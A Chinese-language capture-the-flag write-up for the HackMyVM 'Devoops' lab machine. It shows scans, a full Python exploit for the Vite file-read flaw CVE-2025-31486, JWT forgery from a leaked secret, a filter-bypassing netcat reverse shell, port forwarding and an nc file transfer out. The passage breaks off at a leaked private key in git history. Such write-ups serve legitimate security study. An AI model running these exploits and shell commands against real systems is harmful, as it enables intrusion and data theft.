---
date: 2025-07-16T15:26:19+08:00
title : 'HackMyVM-Devoops'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O -p 3000 192.168.0.104 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-16 03:28 EDT
Nmap scan report for 192.168.0.104
Host is up (0.00070s latency).

PORT     STATE SERVICE VERSION
3000/tcp open  ppp?
| fingerprint-strings:
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, Help, Kerberos, NCP, RPCCheck, SMBProgNeg, SSLSessionReq, TLSSessionReq, TerminalServerCookie, X11Probe:
|     HTTP/1.1 400 Bad Request
|   FourOhFourRequest, GetRequest:
|     HTTP/1.1 403 Forbidden
|     Vary: Origin
|     Content-Type: text/plain
|     Date: Wed, 16 Jul 2025 07:28:14 GMT
|     Connection: close
|     Blocked request. This host (undefined) is not allowed.
|     allow this host, add undefined to `server.allowedHosts` in vite.config.js.
|   HTTPOptions, RTSPRequest:
|     HTTP/1.1 204 No Content
|     Vary: Origin, Access-Control-Request-Headers
|     Access-Control-Allow-Methods: GET,HEAD,PUT,PATCH,POST,DELETE
|     Content-Length: 0
|     Date: Wed, 16 Jul 2025 07:28:14 GMT
|_    Connection: close
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3000-TCP:V=7.95%I=7%D=7/16%Time=68775491%P=x86_64-pc-linux-gnu%r(Ge
SF:tRequest,FE,"HTTP/1\.1\x20403\x20Forbidden\r\nVary:\x20Origin\r\nConten
SF:t-Type:\x20text/plain\r\nDate:\x20Wed,\x2016\x20Jul\x202025\x2007:28:14
SF:\x20GMT\r\nConnection:\x20close\r\n\r\nBlocked\x20request\.\x20This\x20
SF:host\x20\(undefined\)\x20is\x20not\x20allowed\.\nTo\x20allow\x20this\x2
SF:0host,\x20add\x20undefined\x20to\x20`server\.allowedHosts`\x20in\x20vit
SF:e\.config\.js\.")%r(Help,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n
SF:")%r(NCP,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(HTTPOptions
SF:,D2,"HTTP/1\.1\x20204\x20No\x20Content\r\nVary:\x20Origin,\x20Access-Co
SF:ntrol-Request-Headers\r\nAccess-Control-Allow-Methods:\x20GET,HEAD,PUT,
SF:PATCH,POST,DELETE\r\nContent-Length:\x200\r\nDate:\x20Wed,\x2016\x20Jul
SF:\x202025\x2007:28:14\x20GMT\r\nConnection:\x20close\r\n\r\n")%r(RTSPReq
SF:uest,D2,"HTTP/1\.1\x20204\x20No\x20Content\r\nVary:\x20Origin,\x20Acces
SF:s-Control-Request-Headers\r\nAccess-Control-Allow-Methods:\x20GET,HEAD,
SF:PUT,PATCH,POST,DELETE\r\nContent-Length:\x200\r\nDate:\x20Wed,\x2016\x2
SF:0Jul\x202025\x2007:28:14\x20GMT\r\nConnection:\x20close\r\n\r\n")%r(RPC
SF:Check,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(DNSVersionBind
SF:ReqTCP,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(DNSStatusRequ
SF:estTCP,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(SSLSessionReq
SF:,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(TerminalServerCooki
SF:e,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(TLSSessionReq,1C,"
SF:HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(Kerberos,1C,"HTTP/1\.1\x
SF:20400\x20Bad\x20Request\r\n\r\n")%r(SMBProgNeg,1C,"HTTP/1\.1\x20400\x20
SF:Bad\x20Request\r\n\r\n")%r(X11Probe,1C,"HTTP/1\.1\x20400\x20Bad\x20Requ
SF:est\r\n\r\n")%r(FourOhFourRequest,FE,"HTTP/1\.1\x20403\x20Forbidden\r\n
SF:Vary:\x20Origin\r\nContent-Type:\x20text/plain\r\nDate:\x20Wed,\x2016\x
SF:20Jul\x202025\x2007:28:14\x20GMT\r\nConnection:\x20close\r\n\r\nBlocked
SF:\x20request\.\x20This\x20host\x20\(undefined\)\x20is\x20not\x20allowed\
SF:.\nTo\x20allow\x20this\x20host,\x20add\x20undefined\x20to\x20`server\.a
SF:llowedHosts`\x20in\x20vite\.config\.js\.");
MAC Address: 08:00:27:77:DC:AC (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.85 seconds

$ feroxbuster -u ' http://192.168.0.104:3000/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt,zip -C 404,502

200      GET       15l       33w      414c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        2l        5w      301c http://192.168.0.104:3000/@fs/.txt
200      GET        2l        5w      301c http://192.168.0.104:3000/.txt
403      GET       11l       32w      361c http://192.168.0.104:3000/@fs/
403      GET       11l       32w      365c http://192.168.0.104:3000/@fs/home
200      GET        2l        5w      329c http://192.168.0.104:3000/@fs/@fs/.txt
403      GET       11l       32w      366c http://192.168.0.104:3000/@fs/media
200      GET        6l       33w     1651c http://192.168.0.104:3000/@id/__vite-browser-external:util
200      GET        6l       33w     1705c http://192.168.0.104:3000/@id/__vite-browser-external:child_process
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/bin
200      GET     3619l    12885w   131325c http://192.168.0.104:3000/node_modules/.vite/deps/jsonwebtoken.js
200      GET      409l     1268w    14271c http://192.168.0.104:3000/node_modules/.vite/deps/dotenv_config.js
200      GET    23255l    66454w   915023c http://192.168.0.104:3000/node_modules/.vite/deps/express.js
200      GET      130l      348w    21764c http://192.168.0.104:3000/server
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/lib
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/dev
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/etc
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/tmp
200      GET        1l        1w      189c http://192.168.0.104:3000/sign
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/sys
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/var
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/usr
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/run
403      GET       11l       32w      365c http://192.168.0.104:3000/@fs/boot
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/opt
403      GET       11l       32w      364c http://192.168.0.104:3000/@fs/srv
403      GET       11l       32w      365c http://192.168.0.104:3000/@fs/proc
401      GET        1l        2w       48c http://192.168.0.104:3000/execute
200      GET     1093l     3034w   176495c http://192.168.0.104:3000/@vite/client
```

是一个 vue + vire 框架的页面

![截图 1](assets/001.png)

可以看到更新时间是 2025-02-26 (2月没有26号啊)

在三月份的时候 vite 爆出 CVE-2025-30208 的漏洞，我们可以尝试利用

```text
https://github.com/ThumpBo/CVE-2025-30208-EXP
https://github.com/Ly4j/CVE-2025-31486
```

这里我们也能进一步确认 CVE-2025-31486 是存在的

脚本地址 https://raw.githubusercontent.com/Ly4j/CVE-2025-31486/refs/heads/main/CVE-2025-31486-PoC.py

```text
$ python CVE-2025-31486-PoC.py http://192.168.0.104:3000/

🔥 CVE-2025-31486 Vite SSR Arbitrary File Read PoC | Author: Ly4j


[+] Testing file: etc/passwd
  [+] Trying: http://192.168.0.104:3000/etc/passwd?.svg?.wasm?init
  [!] Potential vulnerability detected!

[✓] Decoded file content:

root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin
cron:x:16:16:cron:/var/spool/cron:/sbin/nologin
ftp:x:21:21::/var/lib/ftp:/sbin/nologin
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
games:x:35:35:games:/usr/games:/sbin/nologin
ntp:x:123:123:NTP:/var/empty:/sbin/nologin
guest:x:405:100:guest:/dev/null:/sbin/nologin
nobody:x:65534:65534:nobody:/:/sbin/nologin
klogd:x:100:101:klogd:/dev/null:/sbin/nologin
chrony:x:101:102:chrony:/var/log/chrony:/sbin/nologin
runner:x:1000:1000:::/bin/sh
hana:x:1001:100::/home/hana:/bin/sh
gitea:x:102:82:gitea:/var/lib/gitea:/bin/sh


[✓] Confirmed: etc/passwd content is valid. ✅ Vulnerable!
```

主页其实提示我们可以去找一下 server.js，而且其实通过扫描也能够发现

![截图 2](assets/002.png)

```text
$ curl -s http://192.168.0.104:3000/server.js
import __vite__cjsImport0_express from "/node_modules/.vite/deps/express.js?v=8bc9628c"; const express = __vite__cjsImport0_express.__esModule ? __vite__cjsImport0_express.default : __vite__cjsImport0_express;
import __vite__cjsImport1_jsonwebtoken from "/node_modules/.vite/deps/jsonwebtoken.js?v=8bc9628c"; const jwt = __vite__cjsImport1_jsonwebtoken.__esModule ? __vite__cjsImport1_jsonwebtoken.default : __vite__cjsImport1_jsonwebtoken;
import "/node_modules/.vite/deps/dotenv_config.js?v=8bc9628c"
import __vite__cjsImport3_child_process from "/@id/__vite-browser-external:child_process"; const exec = __vite__cjsImport3_child_process["exec"];
import __vite__cjsImport4_util from "/@id/__vite-browser-external:util"; const promisify = __vite__cjsImport4_util["promisify"];

const app = express();

const address = 'localhost';
const port = 3001;

const exec_promise = promisify(exec);

const COMMAND_FILTER = process.env.COMMAND_FILTER
    ? process.env.COMMAND_FILTER.split(',')
        .map(cmd => cmd.trim().toLowerCase())
        .filter(cmd => cmd !== '')
    : [];

app.use(express.json());

function is_safe_command(cmd) {
    if (!cmd || typeof cmd !== 'string') {
        return false;
    }
    if (COMMAND_FILTER.length === 0) {
        return false;
    }

    const lower_cmd = cmd.toLowerCase();

    for (const forbidden of COMMAND_FILTER) {
        const regex = new RegExp(`\\b${forbidden.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}\\b|^${forbidden.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}$`, 'i');
        if (regex.test(lower_cmd)) {
            return false;
        }
    }

    if (/[;&|]/.test(cmd)) {
        return false;
    }
    if (/[<>]/.test(cmd)) {
        return false;
    }
    if (/[`$()]/.test(cmd)) {
        return false;
    }

    return true;
}

async function execute_command_sync(command) {
    try {
        const { stdout, stderr } = await exec_promise(command);

        if (stderr) {
            return { status: false, data: { stdout, stderr } };
        }
        return { status: true, data: { stdout, stderr } };
    } catch (error) {
        return { status: true, data: error.message };
    }
}

app.get('/', (req, res) => {
    return res.json({
        'status': 'working',
        'data': `listening on http://${address}:${port}`
    })
})

app.get('/api/sign', (req, res) => {
    return res.json({
        'status': 'signed',
        'data': jwt.sign({
            uid: -1,
            role: 'guest',
        }, process.env.JWT_SECRET, { expiresIn: '1800s' }),
    });
});

app.get('/api/execute', async (req, res) => {
    const authorization_header_raw = req.headers['authorization'];
    if (!authorization_header_raw || !authorization_header_raw.startsWith('Bearer ')) {
        return res.status(401).json({
            'status': 'rejected',
            'data': 'permission denied'
        });
    }

    const jwt_raw = authorization_header_raw.split(' ')[1];

    try {
        const payload = jwt.verify(jwt_raw, process.env.JWT_SECRET);
        if (payload.role !== 'admin') {
            return res.status(403).json({
                'status': 'rejected',
                'data': 'permission denied'
            });
        }
    } catch (err) {
        return res.status(401).json({
            'status': 'rejected',
            'data': `permission denied`
        });
    }

    const command = req.query.cmd;

    const is_command_safe = is_safe_command(command);
    if (!is_command_safe) {
        return res.status(401).json({
            'status': 'rejected',
            'data': `this command is unsafe`
        });
    }

    const result = await execute_command_sync(command);

    return res.json({
        'status': result.status === true ? 'executed' : 'failed',
        'data': result.data
    })
});

app.listen(port, address, () => {
    console.log(`Listening on http://${address}:${port}`)
});
...
```

对这个代码进行分析，可以获得以下信息

/api/sign端点：为guest用户签发一个JWT令牌，使用process.env.JWT_SECRET作为密钥。这个令牌的有效期是1800秒（30分钟）。

/api/execute端点：需要Bearer Token进行认证。它验证JWT令牌，并检查payload中的role是否为admin。如果不是admin，则拒绝。然后，它从查询参数中获取cmd命令，使用is_safe_command检查命令是否安全。如果安全，则执行该命令并返回结果。

代码中关键敏感信息依赖环境变量：

process.env.JWT_SECRET   // JWT 签名密钥（身份验证核心）

process.env.COMMAND_FILTER // 命令黑名单配置

服务器直接依赖环境变量 JWT_SECRET 进行签名和验签

所以我们如果获取到 .env 文件，可伪造任意管理员令牌

.env 文件预期位置

在 Node.js 项目中通常位于：

项目根目录/

```text
├── server.js
```

├── .env         // 主环境变量文件

├── .env.local   // 本地覆盖配置

```text
└── node_modules/
```

所以我们直接利用漏洞来读取一下，因为没有现成的 exp,所以我们进行一定修改

```text
exp.py

import sys
import requests
import base64
import re
import argparse

# 彩色输出
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
RESET = "\033[0m"

# Burp Suite 代理（HTTP/HTTPS）
# PROXIES = {
#     "http": "http://127.0.0.1:8080",
#     "https": "http://127.0.0.1:8080"
# }
PROXIES = None

def read_file(url, filepath):
```

"""尝试读取指定文件"""

```text
    headers = {
        "Sec-Fetch-Dest": "script"
    }

    print(f"\n{BLUE}[+] Reading file: {filepath}{RESET}")

    # 使用原始的两个payload
    payloads = [
        f"/{filepath}?.svg?.wasm?init",
        f"/@fs/x/x/x/vite-project/?/../../../../../{filepath}?import&?raw"
    ]

    for i, payload in enumerate(payloads, 1):
        target = url.rstrip("/") + payload.replace("\\", "/")
        print(f"  {YELLOW}[{i}] Trying: {target}{RESET}")

        r = requests.get(target, headers=headers, proxies=PROXIES, verify=False, timeout=8)

        if r.status_code == 200 and "import initWasm from" in r.text:
            print(f"  {GREEN}[!] File found with payload {i}!{RESET}")
            if extract_and_display(r.text, filepath):
                return True


    return False

def extract_and_display(resp_text, filepath):
```

"""提取并显示文件内容"""

```text
    match = re.search(r'"data:application/octet-stream;base64,([^"]+)"', resp_text)
    if match:
        b64_data = match.group(1)
        try:
            decoded = base64.b64decode(b64_data).decode("utf-8", errors="replace")
            print(f"\n{GREEN}[✓] Successfully read file: {filepath}{RESET}")
            print(decoded)
            return True
        except Exception as e:
            print(f"{RED}[!] Base64 decode error: {e}{RESET}")
    else:
        print(f"{RED}[!] Base64 content not found in response{RESET}")

    return False

def main():
    parser = argparse.ArgumentParser(
        description="Vite SSR Arbitrary File Read",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Examples:
  python3 exp.py http://127.0.0.1:5173 /etc/passwd
  python3 exp.py http://127.0.0.1:5173 "C:\\windows\\win.ini" -v"""
    )

    parser.add_argument("url", help="Target URL (e.g., http://127.0.0.1:5173)")
    parser.add_argument("file", help="File path to read")
    parser.add_argument("--proxy", help="HTTP proxy (e.g., http://127.0.0.1:8080)")

    args = parser.parse_args()

    # 设置代理
    if args.proxy:
        global PROXIES
        PROXIES = {"http": args.proxy, "https": args.proxy}
        print(f"{YELLOW}[+] Using proxy: {args.proxy}{RESET}")

    print(f"\n🔥 Vite SSR File Read Tool\n")
    print(f"{BLUE}[+] Target: {args.url}{RESET}")
    print(f"{BLUE}[+] File: {args.file}{RESET}")

    success = read_file(args.url, args.file)

    if not success:
        print(f"\n{RED}[X] Could not read the file{RESET}")
        sys.exit(1)
    else:
        print(f"\n{GREEN}[✓] Done{RESET}")

if __name__ == "__main__":
    main()

$ python Documents/code/exp.py http://192.168.0.104:3000/ .env

🔥 Vite SSR File Read Tool

[+] Target: http://192.168.0.104:3000/
[+] File: .env

[+] Reading file: .env
  [1] Trying: http://192.168.0.104:3000/.env?.svg?.wasm?init
  [!] File found with payload 1!

[✓] Successfully read file: .env
JWT_SECRET='2942szKG7Ev83aDviugAa6rFpKixZzZz'
COMMAND_FILTER='nc,python,python3,py,py3,bash,sh,ash,|,&,<,>,ls,cat,pwd,head,tail,grep,xxd'


[✓] Done

$ jwt_tool -T eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOi0xLCJyb2xlIjoiZ3Vlc3QiLCJpYXQiOjE3NTI3MjA2NzYsImV4cCI6MTc1MjcyMjQ3Nn0.bMQIG6T1881yfyTFOUKvA1ZVKwspUQ7iySCLZBfZxHA -S hs256 -p 2942szKG7Ev83aDviugAa6rFpKixZzZz

        \   \        \         \          \                    \
   \__   |   |  \     |\__    __| \__    __|                    |
         |   |   \    |      |          |       \         \     |
         |        \   |      |          |    __  \     __  \    |
  \      |      _     |      |          |   |     |   |     |   |
   |     |     / \    |      |          |   |     |   |     |   |
\        |    /   \   |      |          |\        |\        |   |
 \______/ \__/     \__|   \__|      \__| \______/  \______/ \__|
 Version 2.2.7                \______|             @ticarpi

Original JWT:


====================================================================
This option allows you to tamper with the header, contents and
signature of the JWT.
====================================================================

Token header values:
[1] alg = "HS256"
[2] typ = "JWT"
[3] *ADD A VALUE*
[4] *DELETE A VALUE*
[0] Continue to next step

Please select a field number:
(or 0 to Continue)
> 0

Token payload values:
[1] uid = -1
[2] role = "guest"
[3] iat = 1752720676    ==> TIMESTAMP = 2025-07-16 22:51:16 (UTC)
[4] exp = 1752722476    ==> TIMESTAMP = 2025-07-16 23:21:16 (UTC)
[5] *ADD A VALUE*
[6] *DELETE A VALUE*
[7] *UPDATE TIMESTAMPS*
[0] Continue to next step

Please select a field number:
(or 0 to Continue)
> 2

Current value of role is: guest
Please enter new value and hit ENTER
> admin
[1] uid = -1
[2] role = "admin"
[3] iat = 1752720676    ==> TIMESTAMP = 2025-07-16 22:51:16 (UTC)
[4] exp = 1752722476    ==> TIMESTAMP = 2025-07-16 23:21:16 (UTC)
[5] *ADD A VALUE*
[6] *DELETE A VALUE*
[7] *UPDATE TIMESTAMPS*
[0] Continue to next step

Please select a field number:
(or 0 to Continue)
> 1

Current value of uid is: -1
Please enter new value and hit ENTER
> 0
[1] uid = 0
[2] role = "admin"
[3] iat = 1752720676    ==> TIMESTAMP = 2025-07-16 22:51:16 (UTC)
[4] exp = 1752722476    ==> TIMESTAMP = 2025-07-16 23:21:16 (UTC)
[5] *ADD A VALUE*
[6] *DELETE A VALUE*
[7] *UPDATE TIMESTAMPS*
[0] Continue to next step

Please select a field number:
(or 0 to Continue)
> 0
jwttool_06e7d7efb9ef946e3cb2e40d5ab76253 - Tampered token - HMAC Signing:
[+] eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjAsInJvbGUiOiJhZG1pbiIsImlhdCI6MTc1MjcyMDY3NiwiZXhwIjoxNzUyNzIyNDc2fQ.jboP-CegEnMoL2EJgV0WNzIdlgv7RCt8Z4zIS5zqgTc


$ curl -H "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjAsInJvbGUiOiJhZG1pbiIsImlhdCI6MTc1MjcyMDY3NiwiZXhwIjoxNzUyNzIyNDc2fQ.jboP-CegEnMoL2EJgV0WNzIdlgv7RCt8Z4zIS5zqgTc" "http://192.168.0.104:3000/execute?cmd=id"
{"status":"executed","data":{"stdout":"uid=1000(runner) gid=1000(runner) groups=1000(runner)\n","stderr":""}}
```

进行一些绕过

```text
$ curl -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjAsInJvbGUiOiJhZG1pbiIsImlhdCI6MTc1MjcyMDY3NiwiZXhwIjoxNzUyNzIyNDc2fQ.jboP-CegEnMoL2EJgV0WNzIdlgv7RCt8Z4zIS5zqgTc' 'http://192.168.0.104:3000/execute?cmd=n""c+192.168.0.169+1234+-e+s""h'

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.0.169] from (UNKNOWN) [192.168.0.104] 46037
id
uid=1000(runner) gid=1000(runner) groups=1000(runner)
```

这个系统缺少很多东西，为方便我们不进行反弹shell的升级

```text
netstat -tulnp
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3002          0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:3000            0.0.0.0:*               LISTEN      2690/node
tcp        0      0 127.0.0.1:22            0.0.0.0:*               LISTEN      -
tcp6       0      0 ::1:3001                :::*                    LISTEN      2696/node

./socat TCP-LISTEN:33002,fork TCP4:127.0.0.1:3002 &
./socat TCP-LISTEN:2222,fork TCP4:127.0.0.1:22 &

netstat -tulnp
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3002          0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:33002           0.0.0.0:*               LISTEN      2790/./socat
tcp        0      0 0.0.0.0:2222            0.0.0.0:*               LISTEN      2791/./socat
tcp        0      0 0.0.0.0:3000            0.0.0.0:*               LISTEN      2690/node
tcp        0      0 127.0.0.1:22            0.0.0.0:*               LISTEN      -
tcp6       0      0 ::1:3001                :::*                    LISTEN      2696/node

$ nmap -sVC -O -p 2222,33002 192.168.0.104
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-17 02:08 EDT
Nmap scan report for 192.168.0.104
Host is up (0.00070s latency).

PORT      STATE SERVICE VERSION
2222/tcp  open  ssh     OpenSSH 9.9 (protocol 2.0)
| ssh-hostkey:
|   256 bb:f5:ab:e9:6c:cb:58:a7:51:51:04:b5:d5:2e:ed:a6 (ECDSA)
|_  256 f4:11:49:96:a2:5c:8e:6a:cb:02:bd:aa:ca:cd:b6:94 (ED25519)
33002/tcp open  http    Golang net/http server
|_http-title: Gitea: Git with a cup of tea
|_http-trane-info: Problem with XML parsing of /evox/about
| fingerprint-strings:
|   GenericLines, Help, RTSPRequest:
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest:
|     HTTP/1.0 200 OK
|     Cache-Control: max-age=0, private, must-revalidate, no-transform
|     Content-Type: text/html; charset=utf-8
|     Set-Cookie: i_like_gitea=7b64f3e916d9a053; Path=/; HttpOnly; SameSite=Lax
|     Set-Cookie: _csrf=2sCJoaFbgzXXeo1ggRo_pyuyNSQ6MTc1MjczMjUyMzc3MzA4ODkzNQ; Path=/; Max-Age=86400; HttpOnly; SameSite=Lax
|     X-Frame-Options: SAMEORIGIN
|     Date: Thu, 17 Jul 2025 06:08:43 GMT
|     <!DOCTYPE html>
|     <html lang="en-US" data-theme="gitea-auto">
|     <head>
|     <meta name="viewport" content="width=device-width, initial-scale=1">
|     <title>Gitea: Git with a cup of tea</title>
|     <link rel="manifest" href="data:application/json;base64,eyJuYW1lIjoiR2l0ZWE6IEdpdCB3aXRoIGEgY3VwIG9mIHRlYSIsInNob3J0X25hbWUiOiJHaXRlYTogR2l0IHdpdGggYSBjdXAgb2YgdGVhIiwic3RhcnRfdXJsIjoiaHR0cDovL2Rldm9vcHMuaG12OjMwMDIvIiwiaWNvbnMiOlt7InNyYyI6Imh0dHA6Ly9kZXZvb3BzLmhtdjozMDAyL2Fzc2V0cy9pbWcvbG9nby5wbmciLCJ0eXBlIjoiaW1hZ2UvcG5nIiwic2
|   HTTPOptions:
|     HTTP/1.0 405 Method Not Allowed
|     Allow: HEAD
|     Allow: GET
|     Cache-Control: max-age=0, private, must-revalidate, no-transform
|     Set-Cookie: i_like_gitea=78b3e1fa06f221d5; Path=/; HttpOnly; SameSite=Lax
|     Set-Cookie: _csrf=5sdEPI6ot5AIXc9Ezo7lM8Xyrfw6MTc1MjczMjUyMzgwOTczNjc0Mg; Path=/; Max-Age=86400; HttpOnly; SameSite=Lax
|     X-Frame-Options: SAMEORIGIN
|     Date: Thu, 17 Jul 2025 06:08:43 GMT
|_    Content-Length: 0
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port33002-TCP:V=7.95%I=7%D=7/17%Time=6878936B%P=x86_64-pc-linux-gnu%r(G
SF:enericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20
SF:text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\
SF:x20Request")%r(GetRequest,2C48,"HTTP/1\.0\x20200\x20OK\r\nCache-Control
SF::\x20max-age=0,\x20private,\x20must-revalidate,\x20no-transform\r\nCont
SF:ent-Type:\x20text/html;\x20charset=utf-8\r\nSet-Cookie:\x20i_like_gitea
SF:=7b64f3e916d9a053;\x20Path=/;\x20HttpOnly;\x20SameSite=Lax\r\nSet-Cooki
SF:e:\x20_csrf=2sCJoaFbgzXXeo1ggRo_pyuyNSQ6MTc1MjczMjUyMzc3MzA4ODkzNQ;\x20
SF:Path=/;\x20Max-Age=86400;\x20HttpOnly;\x20SameSite=Lax\r\nX-Frame-Optio
SF:ns:\x20SAMEORIGIN\r\nDate:\x20Thu,\x2017\x20Jul\x202025\x2006:08:43\x20
SF:GMT\r\n\r\n<!DOCTYPE\x20html>\n<html\x20lang=\"en-US\"\x20data-theme=\"
SF:gitea-auto\">\n<head>\n\t<meta\x20name=\"viewport\"\x20content=\"width=
SF:device-width,\x20initial-scale=1\">\n\t<title>Gitea:\x20Git\x20with\x20
SF:a\x20cup\x20of\x20tea</title>\n\t<link\x20rel=\"manifest\"\x20href=\"da
SF:ta:application/json;base64,eyJuYW1lIjoiR2l0ZWE6IEdpdCB3aXRoIGEgY3VwIG9m
SF:IHRlYSIsInNob3J0X25hbWUiOiJHaXRlYTogR2l0IHdpdGggYSBjdXAgb2YgdGVhIiwic3R
SF:hcnRfdXJsIjoiaHR0cDovL2Rldm9vcHMuaG12OjMwMDIvIiwiaWNvbnMiOlt7InNyYyI6Im
SF:h0dHA6Ly9kZXZvb3BzLmhtdjozMDAyL2Fzc2V0cy9pbWcvbG9nby5wbmciLCJ0eXBlIjoia
SF:W1hZ2UvcG5nIiwic2")%r(HTTPOptions,197,"HTTP/1\.0\x20405\x20Method\x20No
SF:t\x20Allowed\r\nAllow:\x20HEAD\r\nAllow:\x20GET\r\nCache-Control:\x20ma
SF:x-age=0,\x20private,\x20must-revalidate,\x20no-transform\r\nSet-Cookie:
SF:\x20i_like_gitea=78b3e1fa06f221d5;\x20Path=/;\x20HttpOnly;\x20SameSite=
SF:Lax\r\nSet-Cookie:\x20_csrf=5sdEPI6ot5AIXc9Ezo7lM8Xyrfw6MTc1MjczMjUyMzg
SF:wOTczNjc0Mg;\x20Path=/;\x20Max-Age=86400;\x20HttpOnly;\x20SameSite=Lax\
SF:r\nX-Frame-Options:\x20SAMEORIGIN\r\nDate:\x20Thu,\x2017\x20Jul\x202025
SF:\x2006:08:43\x20GMT\r\nContent-Length:\x200\r\n\r\n")%r(RTSPRequest,67,
SF:"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20
SF:charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(
SF:Help,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/pl
SF:ain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Requ
SF:est");
MAC Address: 08:00:27:77:DC:AC (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.88 second


find / -name '*gitea*' 2>/dev/null
...
/opt/gitea
...
```

可以看到 /opt 下有个 gitea 的文件夹

```text
tar -cvzf gitea.tar.gz /opt/gitea

$ nc -lvnp 4444 > gitea.tar.gz
nc 192.168.0.169 4444 < gitea.tar.gz
```

进入 opt/gitea/git/hana/node.git

```text
$ git log
commit 1994a70bbd080c633ac85a339fd85a8635c63893 (HEAD -> main)
Author: azwhikaru <37921907+azwhikaru@users.noreply.github.com>
Date:   Mon Apr 21 14:36:12 2025 +0800

    del: oops!

commit 02c0f912f6e5b09616580d960f3e5ee33b06084a
Author: azwhikaru <37921907+azwhikaru@users.noreply.github.com>
Date:   Mon Apr 21 14:34:37 2025 +0800

    init: init commit


$ git diff 1994a70b 02c0f912f
diff --git a/id_ed25519 b/id_ed25519
new file mode 100644
index 0000000..a2626a4
--- /dev/null
+++ b/id_ed25519
@@ -0,0 +1,7 @@
+-----BEGIN OPENSSH PRIVATE KEY-----
